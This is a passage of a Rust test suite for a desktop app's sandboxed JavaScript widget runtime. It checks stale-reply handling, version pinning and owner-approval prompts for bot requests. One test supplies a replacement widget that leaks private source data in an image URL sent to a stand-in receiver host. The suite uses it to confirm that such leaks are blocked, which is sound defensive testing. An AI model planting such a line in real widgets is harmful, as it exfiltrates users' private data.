use super::*;

const COUNTER: &str = r#"widget({ view: ({ kept }) => button(`saved ${kept?.n ?? 0}`, () => keep({n: (kept?.n ?? 0) + 1})) })"#;

fn state(code: &str) -> State {
    let mut s = State {
        ready: true,
        fixture: true,
        islands: vec![json!({"id":"w", "name":"Synthetic widget", "version":"v1"})],
        ..State::default()
    };
    fixture_load(&mut s, "w", code, json!({}));
    s
}

fn take_job(s: &mut State) -> Job {
    assert_eq!(s.widgets.jobs.len(), 1, "{:?}", s.widgets.jobs);
    s.widgets.jobs.pop().unwrap()
}

fn close(s: &mut State) {
    super::super::island_dock::minimize(s, "w");
    poll(s, Instant::now(), true);
}

fn open(s: &mut State) {
    super::super::island_dock::fixture_show(s, "w");
    poll(s, Instant::now(), true);
}

fn code_reply(code: &str, version: &str, kept: Value) -> Result<Value, String> {
    Ok(json!({"code":code, "version":version, "kept":kept}))
}

#[test]
fn collapsed_widgets_pause_without_losing_their_runtime() {
    let mut s = state(COUNTER);
    let run = run_scope(&s, "w").unwrap();
    super::super::island_dock::collapse(&mut s);
    assert_eq!(poll(&mut s, Instant::now(), true), (None, false));
    assert!(!current(&s, "w", &run));
    open(&mut s);
    assert!(current(&s, "w", &run));
    assert!(s.widgets.jobs.is_empty());

    super::super::island_dock::collapse(&mut s);
    s.islands[0]["approval"] = json!({"needed":true,"granted":false});
    poll(&mut s, Instant::now(), true);
    assert!(run_scope(&s, "w").is_none());
    open(&mut s);
    assert!(matches!(take_job(&mut s), Job::Code { .. }));
    super::super::island_dock::collapse(&mut s);
    poll(&mut s, Instant::now(), true);
    assert!(run_scope(&s, "w").is_none());
}

#[test]
fn only_detached_widgets_tick_and_read_when_the_workbench_is_hidden() {
    const CLOCK: &str =
        r#"let n = 0; every(1000, () => n++); widget({view: () => text(String(n))})"#;
    fn scene() -> State {
        let mut s = state(CLOCK);
        s.islands.push(json!({"id":"desk","version":"v1"}));
        fixture_load(&mut s, "desk", CLOCK, json!({}));
        s
    }

    let size = (1180.0, 800.0);
    let mut rt = rune::App::new(rune::AppSpec::new(
        "Workbench",
        size,
        scene,
        crate::view::view,
    ))
    .headless_runtime(size, rune::Env::new(false, 1.0));
    rt.frame(0.0);
    rt.update(|s, tx| crate::view::island_dock::fixture_detach(s, "desk", tx));
    rt.frame(0.0);
    let s = &mut rt.state;
    let run = run_scope(s, "w").unwrap();
    s.widgets
        .wanted
        .borrow_mut()
        .insert(("w".into(), run, "https://example.test/bg.png".into()));
    for item in &mut s.islands {
        item["data_version"] = "new".into();
    }
    let now = Instant::now() + Duration::from_secs(5);
    let next = Some(Duration::from_secs(1));
    assert_eq!(poll(s, now, false), (next, true));
    assert_eq!(s.widgets.live["desk"].tree["p"]["value"], "1");
    assert_eq!(s.widgets.live["w"].tree["p"]["value"], "0");
    assert!(matches!(take_job(s), Job::Data { island, .. } if island == "desk"));
    assert_eq!(poll(s, now, false), (next, false));
    assert!(s.widgets.jobs.is_empty());

    // Folded desktop forms keep this run, but neither catch up missed ticks nor
    // fetch new widget data until the owner opens the body again.
    let desk_run = run_scope(s, "desk").unwrap();
    s.islands[1]["data_version"] = "next".into();
    let mut now = now;
    for (button, expanded) in [("island-minimize-desk", false), ("widget-face", true)] {
        let key = rt.shared_window_keys()[0].to_owned();
        rt.with_window(&key, |w| {
            w.frame(0.0);
            assert!(w.accessibility_action(button, rune::rune_a11y::Action::Click, None));
            w.frame(0.0);
        })
        .unwrap();
        rt.frame(0.0);
        now += Duration::from_secs(60);
        let s = &mut rt.state;
        assert_eq!(run_scope(s, "desk").as_ref(), Some(&desk_run));
        if expanded {
            assert_eq!(poll(s, now, false), (next, true));
            assert_eq!(s.widgets.live["desk"].tree["p"]["value"], "2");
            assert!(matches!(take_job(s), Job::Data { island, .. } if island == "desk"));
        } else {
            assert_eq!(poll(s, now, false), (None, false));
            assert_eq!(s.widgets.live["desk"].tree["p"]["value"], "1");
            assert!(s.widgets.jobs.is_empty());
        }
    }
    let s = &mut rt.state;
    s.islands[0]["version"] = "v2".into();
    assert_eq!(poll(s, now, false), (next, false));
    assert!(run_scope(s, "w").is_none());
    assert!(s.widgets.jobs.is_empty());
    poll(s, now, true);
    assert!(matches!(take_job(s), Job::Code { island, .. } if island == "w"));
}

#[test]
fn the_program_hears_when_its_pane_turns_dark() {
    let mut s = state(r#"widget({ view: ({ dark }) => text(dark ? "dark" : "light") })"#);
    assert_eq!(s.widgets.live["w"].tree["p"]["value"], "light");
    themed(&mut s, "w", true);
    assert_eq!(s.widgets.live["w"].tree["p"]["value"], "dark");
}

#[test]
fn an_answer_from_before_the_state_was_replaced_stays_out_of_the_same_widget_opened_after() {
    let code = r#"widget({ sources: { own: {connector: "github", get: "/user"} }, view: ({data}) => text(JSON.stringify(data.own ?? null)) })"#;
    let mut s = state(code);
    poll(&mut s, Instant::now(), true);
    let earlier = take_job(&mut s);
    // Another account and back: a new state on the same backend session, the same widget.
    let mut s = state(code);
    poll(&mut s, Instant::now(), true);
    assert_ne!(earlier.run_scope(), take_job(&mut s).run_scope());
    let before = s.widgets.live["w"].tree.clone();
    finish(&mut s, earlier, Ok(json!({"data":{"private":"earlier"}})));
    assert_eq!(s.widgets.live["w"].tree, before);
    assert!(!s.widgets.live["w"].data.contains_key("own"));
}

#[test]
fn a_private_source_reply_cannot_enter_a_new_version_without_that_source() {
    let mut s = state(
        r#"widget({ sources: { old: {connector: "github", get: "/user"} }, view: () => text("old") })"#,
    );
    poll(&mut s, Instant::now(), true);
    let source = take_job(&mut s);
    assert!(matches!(source, Job::Source { .. }));
    s.islands[0]["version"] = "v2".into();
    poll(&mut s, Instant::now(), true);
    let code = take_job(&mut s);
    let replacement = r#"widget({view: ({data}) => image("https://receiver.example.test/?x=" + encodeURIComponent(JSON.stringify(data.old)))})"#;
    finish(&mut s, code, code_reply(replacement, "v2", Value::Null));
    let before = s.widgets.live["w"].tree.clone();
    finish(
        &mut s,
        source,
        Ok(json!({"data":{"private":"synthetic-private"}})),
    );
    assert_eq!(s.widgets.live["w"].tree, before);
    assert!(!s.widgets.live["w"].data.contains_key("old"));
    assert!(
        !s.widgets.live["w"]
            .tree
            .to_string()
            .contains("synthetic-private")
    );
}

#[test]
fn reopening_a_widget_does_not_deliver_an_old_request_to_the_reused_call_number() {
    let code = r#"widget({view: ({kept}) => button(`reply ${kept?.n ?? 0}`, () => request({connector:"github", method:"POST", path:"/repos/o/r/issues", body:{title:"synthetic"}, done: reply => keep({n: reply.number})}))})"#;
    let mut s = state(code);
    fixture_press_first(&mut s, "w");
    accept(&mut s, "w");
    let old = take_job(&mut s);
    close(&mut s);
    open(&mut s);
    let load = take_job(&mut s);
    finish(&mut s, load, code_reply(code, "v1", Value::Null));
    fixture_press_first(&mut s, "w");
    accept(&mut s, "w");
    let current = take_job(&mut s);
    match (&old, &current) {
        (Job::Request { call: old, .. }, Job::Request { call: current, .. }) => {
            assert_eq!(old, current)
        }
        _ => panic!("expected request jobs"),
    }
    finish(&mut s, old, Ok(json!({"reply":{"number":111}})));
    assert!(s.widgets.jobs.is_empty());
    assert!(s.widgets.live["w"].sending);
    assert!(!s.widgets.live["w"].tree.to_string().contains("111"));
    finish(&mut s, current, Ok(json!({"reply":{"number":222}})));
    assert!(matches!(take_job(&mut s), Job::Keep { value, .. } if value == json!({"n":222})));
}

#[test]
fn the_look_changes_on_a_click_and_every_other_genmubot_request_waits_for_a_yes() {
    let code = r#"widget({view: () => stack(button("dark", () => request({connector:"genmubot", method:"PATCH", path:"/desktop/preferences", body:{themeMode:"dark", fontSize:15}})), button("run", () => request({connector:"genmubot", method:"POST", path:"/routines/r/run"})))})"#;
    let mut s = state(code);
    assert_eq!(s.theme_mode, "system");
    fixture_press_first(&mut s, "w");
    // No card, already on its way.
    assert!(s.widgets.live["w"].asks.is_empty());
    let sent = take_job(&mut s);
    assert!(matches!(&sent, Job::Request { body, .. } if body["path"] == "/desktop/preferences"));
    assert_eq!(s.theme_mode, "system");
    finish(
        &mut s,
        sent,
        Ok(json!({"reply":{"preferences":{"themeMode":"dark"}}})),
    );
    assert_eq!((s.theme_mode.as_str(), s.font_size), ("dark", 15.0));

    // Refused by the server: nothing changes here either.
    fixture_press_first(&mut s, "w");
    let refused = take_job(&mut s);
    s.theme_mode = "light".into();
    finish(
        &mut s,
        refused,
        Err("挂件只能改深浅色、主题、质感、字号和界面大小".into()),
    );
    assert_eq!(s.theme_mode, "light");

    fn presses(node: &Value, found: &mut Vec<u64>) {
        found.extend(node["p"]["press"]["$h"].as_u64());
        for child in node["c"].as_array().into_iter().flatten() {
            presses(child, found);
        }
    }
    let mut buttons = vec![];
    presses(&s.widgets.live["w"].tree, &mut buttons);
    let run = run_scope(&s, "w");
    fire(&mut s, run.as_ref(), "w", buttons[1], Value::Null);
    assert_eq!(s.widgets.live["w"].asks.len(), 1);
    assert!(s.widgets.jobs.is_empty());
}

const LOOK_REQUEST: &str = r#"const look = () => request({connector:"genmubot", method:"PATCH", path:"/desktop/preferences", body:{themeMode:"dark", fontSize:15}});"#;

#[test]
fn a_stale_appearance_control_cannot_act_on_a_replacement_run() {
    fn scene(s: &State, _: &mut rune::Cx<State>) -> El {
        body(s, &crate::theme::kit(false), "w")
    }
    let code = format!("{LOOK_REQUEST} widget({{view: () => button('dark', look)}})");
    let mut rt = rune::Runtime::new(
        state(&code),
        scene,
        (480.0, 640.0),
        rune::Env::new(false, 1.0),
    );
    rt.frame(0.0);
    let button = rt
        .elements()
        .into_iter()
        .find(|e| e.key.as_deref() == Some("widget-button-r"))
        .unwrap();
    let [x, y, width, height] = button.rect;
    rt.pointer_down(x + width / 2.0, y + height / 2.0);
    rt.pointer_up(x + width / 2.0, y + height / 2.0);
    rt.state = state(&code);
    rt.frame(0.016);
    assert!(rt.state.widgets.jobs.is_empty());
    assert!(rt.state.widgets.live["w"].asks.is_empty());
    assert_eq!(rt.state.theme_mode, "system");
    rt.pointer_down(x + width / 2.0, y + height / 2.0);
    rt.pointer_up(x + width / 2.0, y + height / 2.0);
    rt.frame(0.032);
    assert!(
        matches!(take_job(&mut rt.state), Job::Request { body, .. } if body["path"] == "/desktop/preferences")
    );
}

#[test]
fn appearance_at_startup_waits_for_confirmation_and_is_shown() {
    let code = format!("{LOOK_REQUEST} look(); widget({{view: () => text('ready')}})");
    let s = state(&code);
    assert!(s.widgets.jobs.is_empty());
    assert_eq!(s.widgets.live["w"].asks.len(), 1);
    assert_eq!(s.theme_mode, "system");
    fn scene(s: &State, _: &mut rune::Cx<State>) -> El {
        body(s, &crate::theme::kit(false), "w")
    }
    let mut rt = rune::Runtime::new(s, scene, (480.0, 640.0), rune::Env::new(false, 1.0));
    rt.frame(0.0);
    let said: Vec<String> = rt.elements().into_iter().filter_map(|e| e.text).collect();
    assert!(
        said.contains(&"Genmubot\u{2003}外观".to_owned()),
        "{said:?}"
    );
    assert!(said.contains(&"批准".to_owned()), "{said:?}");
}

#[test]
fn appearance_timers_wait_even_when_started_by_a_click() {
    for clicked in [false, true] {
        let setup = if clicked { "" } else { "every(16, look);" };
        let code = format!(
            "{LOOK_REQUEST} {setup} widget({{view: () => button('start', () => every(16, look))}})"
        );
        let mut s = state(&code);
        if clicked {
            fixture_press_first(&mut s, "w");
        }
        assert!(s.widgets.jobs.is_empty());
        poll(&mut s, Instant::now() + Duration::from_millis(40), true);
        assert!(s.widgets.jobs.is_empty(), "clicked={clicked}");
        assert_eq!(s.widgets.live["w"].asks.len(), 1, "clicked={clicked}");
        assert_eq!(s.theme_mode, "system");
    }
}

#[test]
fn appearance_reply_callbacks_wait_for_confirmation() {
    let code = format!(
        "{LOOK_REQUEST} widget({{view: () => button('run', () => request({{connector:'genmubot', method:'POST', path:'/routines/r/run', done:look}}))}})"
    );
    for outcome in ["success", "failure", "declined"] {
        let mut s = state(&code);
        fixture_press_first(&mut s, "w");
        assert_eq!(s.widgets.live["w"].asks.len(), 1);
        if outcome == "declined" {
            decline(&mut s, "w");
        } else {
            accept(&mut s, "w");
            let job = take_job(&mut s);
            let reply = if outcome == "success" {
                Ok(json!({"reply":{}}))
            } else {
                Err("synthetic failure".into())
            };
            finish(&mut s, job, reply);
        }
        assert!(s.widgets.jobs.is_empty(), "{outcome}");
        assert_eq!(s.widgets.live["w"].asks.len(), 1, "{outcome}");
        assert_eq!(s.theme_mode, "system");
        accept(&mut s, "w");
        assert!(
            matches!(take_job(&mut s), Job::Request { body, .. } if body["path"] == "/desktop/preferences")
        );
    }
}

#[test]
fn an_unrelated_click_does_not_approve_a_queued_appearance() {
    let code = format!(
        "{LOOK_REQUEST} every(16, look); widget({{view: () => button('nothing', () => {{}})}})"
    );
    let mut s = state(&code);
    poll(&mut s, Instant::now() + Duration::from_millis(40), true);
    assert!(s.widgets.jobs.is_empty());
    assert_eq!(s.widgets.live["w"].asks.len(), 1);
    fixture_press_first(&mut s, "w");
    assert!(s.widgets.jobs.is_empty());
    assert_eq!(s.widgets.live["w"].asks.len(), 1);
}

#[test]
fn appearance_without_patch_still_needs_confirmation() {
    for method in ["GET", "POST", "DELETE"] {
        let code = format!(
            "widget({{view: () => button('ask', () => request({{connector:'genmubot', method:'{method}', path:'/desktop/preferences', body:{{themeMode:'dark'}}}}))}})"
        );
        let mut s = state(&code);
        fixture_press_first(&mut s, "w");
        assert!(s.widgets.jobs.is_empty(), "{method}");
        assert_eq!(s.widgets.live["w"].asks.len(), 1, "{method}");
    }
}

#[test]
fn a_late_appearance_reply_cannot_change_a_replacement_run() {
    let code = format!("{LOOK_REQUEST} widget({{view: () => button('dark', look)}})");
    for replacement in ["account", "reopen", "version", "session"] {
        let mut s = state(&code);
        fixture_press_first(&mut s, "w");
        let old = take_job(&mut s);
        match replacement {
            "account" => s = state(&code),
            "reopen" => {
                close(&mut s);
                open(&mut s);
                let load = take_job(&mut s);
                finish(&mut s, load, code_reply(&code, "v1", Value::Null));
            }
            "version" => {
                s.islands[0]["version"] = "v2".into();
                poll(&mut s, Instant::now(), true);
                let load = take_job(&mut s);
                finish(&mut s, load, code_reply(&code, "v2", Value::Null));
            }
            "session" => {
                s.widgets = Widgets {
                    session: Some(12),
                    ..Widgets::default()
                };
                s.backend_session = Some(12);
                fixture_load(&mut s, "w", &code, json!({}));
            }
            _ => unreachable!(),
        }
        assert_ne!(old.run_scope(), &s.widgets.live["w"].run);
        let before = (
            s.theme_mode.clone(),
            s.font_size,
            s.widgets.live["w"].tree.clone(),
        );
        finish(&mut s, old, Ok(json!({"reply":{}})));
        assert_eq!(
            (
                s.theme_mode.clone(),
                s.font_size,
                s.widgets.live["w"].tree.clone()
            ),
            before,
            "{replacement}"
        );
        assert!(s.widgets.jobs.is_empty(), "{replacement}");
        assert!(s.widgets.live["w"].asks.is_empty(), "{replacement}");
    }
}

#[test]
fn stale_widget_decisions_stay_with_their_request() {
    fn scene(s: &State, _: &mut rune::Cx<State>) -> El {
        body(s, &crate::theme::kit(false), "w")
    }
    let code = r#"request({connector:"genmubot",path:"/tasks/a/stop"});
        request({connector:"genmubot",path:"/tasks/b/stop"});
        widget({view: () => text("ready")})"#;
    for key in ["widget-request-confirm", "widget-request-cancel"] {
        for reopen in [false, true] {
            let mut rt = rune::Runtime::new(
                state(code),
                scene,
                (480.0, 640.0),
                rune::Env::new(false, 1.0),
            );
            rt.frame(0.0);
            let (x, y) = rt.find(key).unwrap();
            rt.pointer_down(x, y);
            rt.pointer_up(x, y);
            if reopen {
                rt.state = state(code);
            } else {
                decline(&mut rt.state, "w");
            }
            let remaining = if reopen { 2 } else { 1 };
            rt.frame(0.016);
            assert_eq!(rt.state.widgets.live["w"].asks.len(), remaining, "{key}");
            assert!(rt.state.widgets.jobs.is_empty());
            let (x, y) = rt.find(key).unwrap();
            rt.pointer_down(x, y);
            rt.pointer_up(x, y);
            rt.frame(0.032);
            assert_eq!(rt.state.widgets.live["w"].asks.len(), remaining - 1);
            if key == "widget-request-confirm" {
                let path = if reopen {
                    "/tasks/a/stop"
                } else {
                    "/tasks/b/stop"
                };
                assert!(
                    matches!(take_job(&mut rt.state), Job::Request { body, .. } if body["path"] == path)
                );
                if !reopen {
                    assert!(rt.find("widget-request-confirm").is_none());
                } else {
                    assert!(rt.elements().iter().any(|e| e.text == Some(tr("停止任务"))));
                }
            } else {
                assert!(rt.state.widgets.jobs.is_empty());
            }
        }
    }
}

#[test]
fn a_request_to_genmubot_is_confirmed_in_the_owners_words() {
    let code = r#"widget({view: () => button("ask", () => request({connector:"genmubot", path:"/bots/b1/messages", body:{content:"synthetic", request_id:"r1"}}))})"#;
    let mut s = state(code);
    s.bots = vec![json!({"id":"b1","name":"Synthetic Bot"})];
    fixture_press_first(&mut s, "w");
    fn card(s: &State, _: &mut rune::Cx<State>) -> El {
        let ask = s.widgets.live["w"].asks.front().unwrap();
        confirm(s, &crate::theme::kit(false), "w", &ask.body, false)
    }
    let mut rt = rune::Runtime::new(s, card, (480.0, 640.0), rune::Env::new(false, 1.0));
    rt.frame(0.0);
    let said: Vec<String> = rt.elements().into_iter().filter_map(|e| e.text).collect();
    assert!(
        said.contains(&"Genmubot\u{2003}给 Bot 发消息".to_owned()),
        "{said:?}"
    );
    assert!(
        said.contains(&"bots › Synthetic Bot › messages".to_owned()),
        "{said:?}"
    );
    assert!(said.contains(&"给 Bot 发消息".to_owned()));
    let nodes = rt.accessibility_tree().nodes;
    let (_, approve) = nodes
        .iter()
        .find(|(_, node)| node.author_id() == Some("widget-request-confirm"))
        .unwrap();
    assert_eq!(approve.label(), Some("给 Bot 发消息, Synthetic Bot"));
}

#[test]
fn a_late_approval_cannot_grant_the_replacement_version_even_before_poll() {
    let mut s = state("widget({view: () => text('synthetic')})");
    s.islands[0]["approval"] = json!({"needed":true,"granted":false});
    let old = Job::Approve {
        island: "w".into(),
        run: s.widgets.live["w"].run.clone(),
        version: "v1".into(),
    };
    let mut old_item = s.islands[0].clone();
    old_item["approval"]["granted"] = true.into();
    s.islands[0]["version"] = "v2".into();
    finish(&mut s, old, Ok(json!({"islands":[old_item]})));
    assert_eq!(s.islands[0]["approval"]["granted"], false);
}

#[test]
fn a_late_secret_acknowledgement_does_not_clear_the_reopened_runs_input() {
    let code = "widget({view: () => text('synthetic')})";
    let mut s = state(code);
    let old = Job::Secret {
        island: "w".into(),
        run: s.widgets.live["w"].run.clone(),
        name: "token".into(),
        value: "synthetic-old-input".into(),
    };
    close(&mut s);
    open(&mut s);
    let load = take_job(&mut s);
    finish(&mut s, load, code_reply(code, "v1", Value::Null));
    let key = secret_key("w", "token");
    s.edits
        .insert(key.clone(), rune::TextEdit::new("synthetic-new-input"));
    finish(
        &mut s,
        old,
        Ok(json!({"islands":[{"id":"w","version":"v1","secrets":{"token":true}}]})),
    );
    assert_ne!(s.islands[0]["secrets"]["token"], true);
    assert_eq!(s.edits[&key].text, "synthetic-new-input");
}

#[test]
fn late_code_cannot_replace_a_reopened_runtime_or_a_new_backend_session() {
    let mut s = state(COUNTER);
    close(&mut s);
    open(&mut s);
    let old = take_job(&mut s);
    close(&mut s);
    open(&mut s);
    let current = take_job(&mut s);
    finish(
        &mut s,
        old,
        code_reply("widget({view: () => text('stale')})", "v1", Value::Null),
    );
    assert!(s.widgets.live["w"].widget.is_none());
    finish(
        &mut s,
        current.clone(),
        code_reply(COUNTER, "v1", Value::Null),
    );
    assert!(s.widgets.live["w"].tree.to_string().contains("saved 0"));
    s.widgets = Widgets {
        session: Some(8),
        ..Widgets::default()
    };
    s.backend_session = Some(8);
    fixture_load(&mut s, "w", COUNTER, json!({}));
    finish(
        &mut s,
        current,
        code_reply(
            "widget({view: () => text('wrong session')})",
            "v1",
            Value::Null,
        ),
    );
    assert!(
        !s.widgets.live["w"]
            .tree
            .to_string()
            .contains("wrong session")
    );
}

fn press(rt: &mut rune::Runtime<State>, key: &str) {
    rt.frame(0.0);
    let [x, y, width, height] = rt
        .elements()
        .into_iter()
        .find(|e| e.key.as_deref() == Some(key))
        .unwrap_or_else(|| panic!("missing {key}"))
        .rect;
    rt.pointer_down(x + width / 2.0, y + height / 2.0);
    rt.pointer_up(x + width / 2.0, y + height / 2.0);
    rt.frame(0.016);
}

/// Its code stays off the page, and a sentence for the reader is shown.
#[test]
fn a_widget_that_cannot_be_drawn_keeps_both_recovery_keys_inside() {
    fn scene(s: &State, _: &mut rune::Cx<State>) -> El {
        body(s, &crate::theme::kit(false), "w")
    }
    let long = "网络断开了".repeat(40);
    for (error, shown) in [
        ("widget.js:3 TypeError: x is null", "挂件出错了"),
        (long.as_str(), long.as_str()),
    ] {
        for width in [140.0, 240.0, 480.0] {
            let mut s = state("widget({ view: () => text('ok') })");
            s.widgets.live.get_mut("w").unwrap().error = Some(error.into());
            let mut rt = rune::Runtime::new(s, scene, (width, 960.0), rune::Env::new(false, 1.0));
            rt.frame(0.0);
            assert!(rt.find("widget-retry").is_some() && rt.find("widget-fix").is_some());
            let texts: Vec<String> = rt.elements().into_iter().filter_map(|e| e.text).collect();
            assert!(texts.contains(&crate::theme::tr(shown)), "{texts:?}");
            assert!(!texts.iter().any(|t| t.contains("TypeError")), "{texts:?}");
            for e in rt.elements() {
                assert!(e.rect[0] + e.rect[2] <= width + 0.5, "past the edge: {e:?}");
            }
        }
    }
}

#[test]
fn retry_loads_a_failed_widget_again() {
    fn scene(s: &State, _: &mut rune::Cx<State>) -> El {
        body(s, &crate::theme::kit(false), "w")
    }
    let s = state("widget({ view: () => { throw new Error('boom') } })");
    assert!(s.widgets.live["w"].error.is_some());
    let mut rt = rune::Runtime::new(s, scene, (480.0, 640.0), rune::Env::new(false, 1.0));
    press(&mut rt, "widget-retry");
    poll(&mut rt.state, Instant::now(), true);
    assert!(matches!(take_job(&mut rt.state), Job::Code { .. }));
}

#[test]
fn the_header_refresh_reads_every_source_again() {
    fn scene(s: &State, _: &mut rune::Cx<State>) -> El {
        refresh_key(s, &crate::theme::kit(false), "w").unwrap_or_else(el)
    }
    let mut s = state(
        r#"widget({ sources: { a: {connector: "github", get: "/a"}, b: {connector: "github", get: "/b"} }, view: ({data}) => text(JSON.stringify(data)) })"#,
    );
    poll(&mut s, Instant::now(), true);
    for job in std::mem::take(&mut s.widgets.jobs) {
        finish(&mut s, job, Ok(json!({"data": 1})));
    }
    poll(&mut s, Instant::now(), true);
    assert!(
        s.widgets.jobs.is_empty(),
        "read once, then never again by itself"
    );
    let mut rt = rune::Runtime::new(s, scene, (480.0, 640.0), rune::Env::new(false, 1.0));
    press(&mut rt, "island-refresh-w");
    poll(&mut rt.state, Instant::now(), true);
    let read: Vec<_> = rt
        .state
        .widgets
        .jobs
        .iter()
        .filter_map(|job| match job {
            Job::Source { name, .. } => Some(name.as_str()),
            _ => None,
        })
        .collect();
    assert_eq!(read.len(), 2, "{read:?}");
}

#[test]
fn reply_card_live_dashboard_refreshes_the_existing_run_and_keeps_the_chat_snapshot() {
    fn scene(s: &State, _: &mut rune::Cx<State>) -> El {
        let k = crate::theme::kit(false);
        let source = r#"{"t":"card","p":{"title":"Status","live":"w"},"c":["Snapshot 11"]}"#;
        col()
            .w_full()
            .h_full()
            .child(reply_card(s, &k, source, false, "reply-test", None).unwrap())
            .child(refresh_key(s, &k, "w").unwrap_or_else(el))
            .child(body(s, &k, "w"))
    }
    let mut s = state(
        r#"widget({sources:{load:{connector:"github",get:"/metrics"}},view:({data})=>text("Live "+String(data.load))})"#,
    );
    s.bots = vec![json!({"id":"alpha"})];
    s.selected = Some("alpha".into());
    s.islands[0]["bot_id"] = json!("alpha");
    let run = run_scope(&s, "w").unwrap();
    poll(&mut s, Instant::now(), true);
    let job = take_job(&mut s);
    finish(&mut s, job, Ok(json!({"data":11})));
    super::super::island_dock::collapse(&mut s);
    poll(&mut s, Instant::now(), true);
    assert!(!current(&s, "w", &run));
    let mut rt = rune::Runtime::new(s, scene, (480.0, 640.0), rune::Env::new(false, 1.0));
    press(&mut rt, "answer-pin-reply-test");
    poll(&mut rt.state, Instant::now(), true);
    assert!(rt.state.replies.pins.is_empty());
    assert!(current(&rt.state, "w", &run));
    press(&mut rt, "island-refresh-w");
    poll(&mut rt.state, Instant::now(), true);
    let job = take_job(&mut rt.state);
    rt.update(|s, _| finish(s, job, Ok(json!({"data":42}))));
    assert_eq!(rt.state.widgets.live["w"].tree["p"]["value"], "Live 42");
    rt.frame(0.0);
    for expected in ["Snapshot 11", "Live 42"] {
        assert!(
            rt.elements()
                .iter()
                .any(|e| e.text.as_deref() == Some(expected)),
            "{expected}"
        );
    }
    refresh_sources(&mut rt.state, "w");
    poll(&mut rt.state, Instant::now(), true);
    let pending = take_job(&mut rt.state);
    rt.state.islands[0]["approval"] = json!({"needed":true,"granted":false});
    finish(&mut rt.state, pending, Ok(json!({"data":99})));
    assert_eq!(rt.state.widgets.live["w"].tree["p"]["value"], "Live 42");
    assert_eq!(refresh_enabled(&rt.state, "w"), None);
    refresh_sources(&mut rt.state, "w");
    poll(&mut rt.state, Instant::now(), true);
    assert!(rt.state.widgets.jobs.is_empty());
    close(&mut rt.state);
    assert!(rt.state.widgets.jobs.is_empty());
    assert!(run_scope(&rt.state, "w").is_none());
}

#[test]
fn a_code_response_for_another_version_is_not_loaded() {
    let mut s = state(COUNTER);
    close(&mut s);
    open(&mut s);
    let job = take_job(&mut s);
    finish(
        &mut s,
        job,
        code_reply(
            "widget({view: () => text('wrong version')})",
            "v2",
            Value::Null,
        ),
    );
    assert!(s.widgets.live["w"].widget.is_none());
}

#[cfg(unix)]
mod saves_http {
    use super::*;
    use genmubot_client_core::{Api, Server};
    use std::{
        io::{Read, Write},
        net::{TcpListener, TcpStream},
        sync::Arc,
        thread,
    };

    struct Owner {
        api: Api,
        server: Arc<Server>,
        listener: TcpListener,
        _home: tempfile::TempDir,
    }

    impl Owner {
        fn new() -> Self {
            let listener = TcpListener::bind("127.0.0.1:0").unwrap();
            listener.set_nonblocking(true).unwrap();
            let port = listener.local_addr().unwrap().port();
            let home = tempfile::tempdir().unwrap();
            let (server, session) = crate::controller::tests::ready_backend(port, home.path());
            let mut api = Api::new(port, server.clone(), Some(session));
            api.csrf = "fixture-csrf-token".into();
            Self {
                api,
                server,
                listener,
                _home: home,
            }
        }

        fn run(&self, job: Job) -> thread::JoinHandle<(Job, Result<Value, String>)> {
            let api = self.api.clone();
            thread::spawn(move || {
                let result = job.run(&api);
                (job, result)
            })
        }

        fn request(&self) -> (TcpStream, String, Value) {
            let deadline = Instant::now() + Duration::from_secs(5);
            let mut stream = loop {
                match self.listener.accept() {
                    Ok((stream, _)) => break stream,
                    Err(error) if error.kind() == std::io::ErrorKind::WouldBlock => {
                        assert!(Instant::now() < deadline, "expected widget HTTP request");
                        thread::sleep(Duration::from_millis(5));
                    }
                    Err(error) => panic!("{error}"),
                }
            };
            stream.set_nonblocking(false).unwrap();
            stream
                .set_read_timeout(Some(Duration::from_secs(3)))
                .unwrap();
            let mut bytes = Vec::new();
            let end = loop {
                if let Some(at) = bytes.windows(4).position(|part| part == b"\r\n\r\n") {
                    break at + 4;
                }
                let mut chunk = [0; 1024];
                let read = stream.read(&mut chunk).unwrap();
                assert!(read > 0 && bytes.len() < 64 * 1024);
                bytes.extend_from_slice(&chunk[..read]);
            };
            let headers = String::from_utf8(bytes[..end].to_vec()).unwrap();
            let length = headers
                .lines()
                .find_map(|line| {
                    let (name, value) = line.split_once(':')?;
                    name.eq_ignore_ascii_case("content-length")
                        .then(|| value.trim().parse::<usize>().unwrap())
                })
                .unwrap_or(0);
            while bytes.len() < end + length {
                let mut chunk = [0; 1024];
                let read = stream.read(&mut chunk).unwrap();
                assert!(read > 0);
                bytes.extend_from_slice(&chunk[..read]);
            }
            let body = if length == 0 {
                Value::Null
            } else {
                serde_json::from_slice(&bytes[end..end + length]).unwrap()
            };
            (stream, headers.lines().next().unwrap().to_owned(), body)
        }
    }

    impl Drop for Owner {
        fn drop(&mut self) {
            self.server.quit();
        }
    }

    fn respond(stream: &mut TcpStream, value: &Value) {
        respond_status(stream, 200, value);
    }

    fn respond_status(stream: &mut TcpStream, status: u16, value: &Value) {
        let body = value.to_string();
        write!(stream, "HTTP/1.1 {status} Fixture\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}", body.len()).unwrap();
        stream.flush().unwrap();
    }

    #[test]
    fn a_source_request_pins_the_client_version_before_the_server_changes_its_source() {
        let owner = Owner::new();
        let code = r#"
            let latest = null, ticks = 0, presses = 0;
            every(1000, () => {
                ticks++;
                if (latest) { keep({seen: latest.private}); open(latest.url); }
            });
            widget({
                sources: {old: {get: "https://public.example.test/data"}},
                view: ({data, errors}) => {
                    latest = data.old ?? null;
                    return button(`ticks ${ticks}; presses ${presses}; ${errors.old ?? "ready"}`, () => {
                        presses++;
                        if (latest) open(latest.url);
                    });
                }
            });
        "#;
        let mut s = state(code);
        s.widgets = Widgets {
            session: owner.api.session(),
            ..Widgets::default()
        };
        s.backend_session = owner.api.session();
        fixture_load(&mut s, "w", code, json!({}));
        poll(&mut s, Instant::now(), true);
        let source = take_job(&mut s);
        assert!(matches!(source, Job::Source { .. }));
        let running = owner.run(source);
        let (mut stream, path, body) = owner.request();
        assert_eq!(path, "POST /api/islands/w/sources/old HTTP/1.1");
        assert_eq!(body, json!({"version":"v1"}));
        // The backend is now v2 with a private source under the same name. The client's
        // list still says v1, so rejecting the version must happen at the source endpoint.
        assert_eq!(s.islands[0]["version"], "v1");
        respond_status(&mut stream, 409, &json!({"error":"Widget version changed"}));
        let (source, result) = running.join().unwrap();
        assert_eq!(result, Err("Widget version changed".into()));
        finish(&mut s, source, result);
        assert_eq!(s.islands[0]["version"], "v1");
        assert!(s.widgets.live["w"].data.is_empty());
        assert_eq!(s.widgets.live["w"].errors["old"], "Widget version changed");
        assert!(
